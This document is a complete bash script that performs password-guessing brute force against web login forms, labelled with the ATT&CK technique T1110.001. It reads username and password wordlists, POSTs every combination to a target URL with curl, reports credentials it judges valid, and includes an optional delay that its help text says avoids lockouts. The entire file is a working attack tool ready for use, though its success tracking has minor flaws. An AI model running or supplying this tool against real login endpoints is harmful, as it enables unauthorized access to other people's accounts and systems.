#!/usr/bin/env bash
# ATT&CK: T1110.001 - Brute Force: Password Guessing
set -euo pipefail

GREEN='\e[32m'; YELLOW='\e[33m'; RED='\e[31m'; RESET='\e[0m'

usage() {
    cat >&2 <<EOF
Usage: $(basename "$0") [options] <url> <wordlist>

  <url>         Login endpoint (e.g. http://10.10.10.10/login)
  <wordlist>    Password list file

Detection (at least one required):
  -s <string>   Success — stop when response CONTAINS this string
  -f <string>   Success — stop when response does NOT contain this string

Targeting:
  -u <user>     Single username
  -U <file>     Username list (one per line)
  -D <data>     POST body template using __USER__ and __PASS__ as placeholders
                (default: "username=__USER__&password=__PASS__")

Options:
  -t <secs>     Request timeout (default: 5)
  -r <secs>     Delay between requests — avoids lockouts (default: 0)
  -x            Stop on first valid credential found
  -h            Show this help

Examples:
  $(basename "$0") -u admin -s "Welcome" http://10.10.10.10/login passwords.txt
  $(basename "$0") -u admin -f "Invalid" http://10.10.10.10/login passwords.txt
  $(basename "$0") -U users.txt -f "Invalid" -r 1 http://10.10.10.10/login pass.txt
  $(basename "$0") -D "mail=__USER__&p=__PASS__" -u admin@corp.com -s "dashboard" \\
      http://10.10.10.10/auth passwords.txt
EOF
    exit 1
}

SUCCESS_STRING=""
FAIL_STRING=""
USER=""
USER_FILE=""
DATA_TEMPLATE="username=__USER__&password=__PASS__"
TIMEOUT=5
DELAY=0
STOP_ON_FIRST=false

while getopts ":s:f:u:U:D:t:r:xh" opt; do
    case $opt in
        s) SUCCESS_STRING=$OPTARG ;;
        f) FAIL_STRING=$OPTARG ;;
        u) USER=$OPTARG ;;
        U) USER_FILE=$OPTARG ;;
        D) DATA_TEMPLATE=$OPTARG ;;
        t) TIMEOUT=$OPTARG ;;
        r) DELAY=$OPTARG ;;
        x) STOP_ON_FIRST=true ;;
        h) usage ;;
        :) echo -e "${RED}[-] Option -$OPTARG requires an argument${RESET}" >&2; usage ;;
        \?) echo -e "${RED}[-] Unknown option: -$OPTARG${RESET}" >&2; usage ;;
    esac
done
shift $((OPTIND - 1))

[[ $# -eq 2 ]] || usage
URL=$1
WORDLIST=$2

[[ -z "$SUCCESS_STRING" && -z "$FAIL_STRING" ]] && {
    echo -e "${RED}[-] Specify at least -s (success string) or -f (fail string)${RESET}" >&2
    usage
}
[[ -z "$USER" && -z "$USER_FILE" ]] && {
    echo -e "${RED}[-] Specify -u <user> or -U <user-file>${RESET}" >&2
    usage
}
[[ -f "$WORDLIST" ]] || { echo -e "${RED}[-] Wordlist not found: $WORDLIST${RESET}" >&2; exit 2; }
[[ -n "$USER_FILE" ]] && { [[ -f "$USER_FILE" ]] || { echo -e "${RED}[-] User file not found: $USER_FILE${RESET}" >&2; exit 2; }; }

is_success() {
    local body=$1
    if [[ -n "$SUCCESS_STRING" ]]; then
        echo "$body" | grep -qF "$SUCCESS_STRING"
    else
        ! echo "$body" | grep -qF "$FAIL_STRING"
    fi
}

try_user() {
    local user=$1
    local total
    total=$(wc -l < "$WORDLIST")
    local count=0

    echo -e "${YELLOW}[*] Attacking user: $user — $total passwords${RESET}"

    while IFS= read -r password; do
        count=$((count + 1))
        printf "\r${YELLOW}[*] %d/%d  %-30s${RESET}" "$count" "$total" "$password"

        data=${DATA_TEMPLATE/__USER__/$user}
        data=${data/__PASS__/$password}

        body=$(curl -s --max-time "$TIMEOUT" -X POST -d "$data" "$URL" 2>/dev/null) || continue

        if is_success "$body"; then
            printf "\r%-80s\r" ""
            echo -e "${GREEN}[+] VALID: $user : $password${RESET}"
            [[ "$STOP_ON_FIRST" == true ]] && return 0
        fi

        sleep "$DELAY"
    done < "$WORDLIST"

    printf "\r%-80s\r" ""
    return 1  # no valid credential found for this user
}

FOUND=false

if [[ -n "$USER" ]]; then
    if try_user "$USER"; then FOUND=true; fi
else
    while IFS= read -r u; do
        if try_user "$u"; then
            FOUND=true
            [[ "$STOP_ON_FIRST" == true ]] && break
        fi
    done < "$USER_FILE"
fi

echo -e "${YELLOW}[*] Done${RESET}"
